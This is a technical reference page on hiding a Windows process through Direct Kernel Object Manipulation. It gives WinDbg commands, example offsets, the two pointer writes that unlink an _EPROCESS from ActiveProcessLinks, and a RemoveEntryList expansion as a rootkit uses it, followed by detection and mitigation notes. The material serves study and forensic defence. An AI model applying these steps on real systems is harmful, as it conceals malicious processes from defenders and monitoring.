# DKOM EPROCESS manipulation (ActiveProcessLinks)

> Unlink an `_EPROCESS` from the `ActiveProcessLinks` doubly-linked list by rewriting its neighbours' `Flink`/`Blink`, hiding the process from every enumerator that walks the list while the thread continues to run and be scheduled.

## Mechanism

!!! note "Why unlinking hides a still-running process"
    On Windows every running process is described by an `nt!_EPROCESS`
    object. These objects are threaded together into one circular,
    doubly-linked list through the `ActiveProcessLinks` member, which is a
    `_LIST_ENTRY`:

    ```
    kd> dt _LIST_ENTRY
    ntdll!_LIST_ENTRY
       +0x000 Flink : Ptr64 _LIST_ENTRY
       +0x008 Blink : Ptr64 _LIST_ENTRY
    ```

    The list head is `nt!PsActiveProcessHead`. Crucially, the `Flink`/`Blink`
    pointers do not point at the start of the `_EPROCESS`; they point at the
    embedded `ActiveProcessLinks` field *inside* the next/previous
    `_EPROCESS`. To get from a list-entry pointer back to the owning
    `_EPROCESS` you subtract the field offset (this is `CONTAINING_RECORD`).

    The invariant being abused is that **process enumeration and scheduling
    are decoupled**. User-mode APIs (`CreateToolhelp32Snapshot`,
    `NtQuerySystemInformation`/`EnumProcesses`) and many kernel callers
    discover processes by walking `ActiveProcessLinks` from
    `PsActiveProcessHead`. The thread scheduler, in contrast, runs threads
    off `KiProcessListHead`/dispatcher state and the per-thread `KTHREAD`,
    not off `ActiveProcessLinks`. So removing an `_EPROCESS` from
    `ActiveProcessLinks` makes the process invisible to enumeration while its
    threads keep executing — the classic Direct Kernel Object Manipulation
    (DKOM) result first demonstrated by Jamie Butler (FU rootkit).

    Unlinking is a pure data-only edit. To splice node `T` out of the list
    you make `T`'s predecessor skip over it and `T`'s successor point back
    past it:

        T.Blink.Flink = T.Flink      (previous node now forwards to next)
        T.Flink.Blink = T.Blink      (next node now backs to previous)

    No new privileges are created and no code runs in the loop body; the two
    neighbouring `_LIST_ENTRY` writes are all it takes. Offsets such as
    `ActiveProcessLinks` and `UniqueProcessId` are build-specific and must be
    confirmed per kernel version with `dt nt!_EPROCESS`.

## Walkthrough

The example offsets below are from one Windows 10 x64 build — confirm them
on your target with `dt nt!_EPROCESS` before relying on them:

```
kd> dt nt!_EPROCESS UniqueProcessId ActiveProcessLinks ImageFileName
   +0x2e8 UniqueProcessId    : Ptr64 Void
   +0x2f0 ActiveProcessLinks : _LIST_ENTRY
   +0x450 ImageFileName      : [15] UChar
```

**1. Locate the target `_EPROCESS`.** Use the PID to find it:

```
kd> !process <pid> 0
PROCESS ffffb208f8b89080
    SessionId: 1  Cid: 0abc    ...
    Image: notepad.exe
```

The `ActiveProcessLinks` field sits at `EPROCESS + 0x2f0`. Read its
`Flink` (next) and `Blink` (prev):

```
kd> dq ffffb208f8b89080+2f0 L2
ffffb208`f8b89370  ffffb208`f8d1e7b0 ffffb208`f8a4c2c0
                    ^Flink (next)     ^Blink (prev)
```

Confirm a neighbour by converting a `Flink` back to its `_EPROCESS` image
name (subtract the field offset, add `ImageFileName`):

```
kd> da ffffb208`f8d1e7b0-2f0+450
ffffb208`f8d1e910  "explorer.exe"
```

**2. Splice the node out.** Let `T = 0xffffb208f8b89370`
(the target's `ActiveProcessLinks`), with `T.Flink = 0xffffb208f8d1e7b0`
and `T.Blink = 0xffffb208f8a4c2c0`. Perform the two writes:

```
kd> ;; prev.Flink = T.Flink   (Blink->Flink is at prev+0)
kd> eq ffffb208`f8a4c2c0      ffffb208`f8d1e7b0
kd> ;; next.Blink = T.Blink   (Flink->Blink is at next+8)
kd> eq ffffb208`f8d1e7b0+8    ffffb208`f8a4c2c0
```

The `+8` on the second write reaches the `Blink` field of the successor
(`Flink` is at +0, `Blink` at +8 in `_LIST_ENTRY`).

**3. Result.** The process is gone from list walks but still alive:

```
kd> !process 0 0
   ... (target no longer appears) ...

kd> !process ffffb208f8b89080 0   ;; direct pointer still resolves
PROCESS ffffb208f8b89080  Image: notepad.exe
```

User-mode `tasklist` / Task Manager no longer show it, yet its threads keep
being scheduled. An equivalent kernel-driver edit uses
`PsLookupProcessByProcessId` to get the `_EPROCESS`, then
`RemoveEntryList(&Process->ActiveProcessLinks)` — which performs exactly the
two pointer writes above (and conventionally self-points the removed entry's
`Flink`/`Blink` to itself to avoid a later double-unlink fault).

??? example "RemoveEntryList expansion (what the driver actually writes)"
    ```c
    // RemoveEntryList(Entry) expands to:
    PLIST_ENTRY Blink = Entry->Blink;   // predecessor
    PLIST_ENTRY Flink = Entry->Flink;   // successor
    Blink->Flink = Flink;               // prev skips Entry
    Flink->Blink = Blink;               // next skips back past Entry
    // (rootkit then sets Entry->Flink = Entry->Blink = Entry;)
    ```

## Detection

- Cross-view / cross-source process comparison: walk `ActiveProcessLinks`
  and also enumerate by an independent source the rootkit did not patch —
  the handle table / object directory (`PspCidTable`), thread scheduler
  lists, or `!process 0 0` vs `EnumProcesses`. A process present in one and
  absent from the other is a hidden-process tell.
- Memory-forensics tools (Volatility `psscan` vs `pslist`): `pslist` walks
  the linked list; `psscan` carves `_EPROCESS` pool tags from physical
  memory and finds unlinked objects.
- Pool tag scanning for `Proc` allocations whose `ActiveProcessLinks` is
  self-referential or points outside the list.

## Mitigation

- Kernel Patch Protection (PatchGuard) and HyperGuard periodically validate
  critical structures; HVCI / VBS and signed-driver enforcement (DSE) raise
  the bar to getting kernel write in the first place.
- The technique requires an existing kernel read/write primitive or a
  signed/vulnerable driver — it is a post-exploitation data-only step, not
  an entry vector. Defending the kernel-write primitive defends against it.

## References

- [ired.team — Manipulating ActiveProcessLinks to Unlink Processes in Userland](https://www.ired.team/miscellaneous-reversing-forensics/windows-kernel-internals/manipulating-activeprocesslinks-to-unlink-processes-in-userland)
- [freedurok — Exploring DKOM for Process Hiding on Windows](https://freedurok.github.io/posts/02_dkom-hiding-process/)
- [Detect hidden (unlinked) processes in memory (ins3cure)](http://ins3cure.blogspot.com/2012/07/detect-hidden-unlinked-processes-in.html)
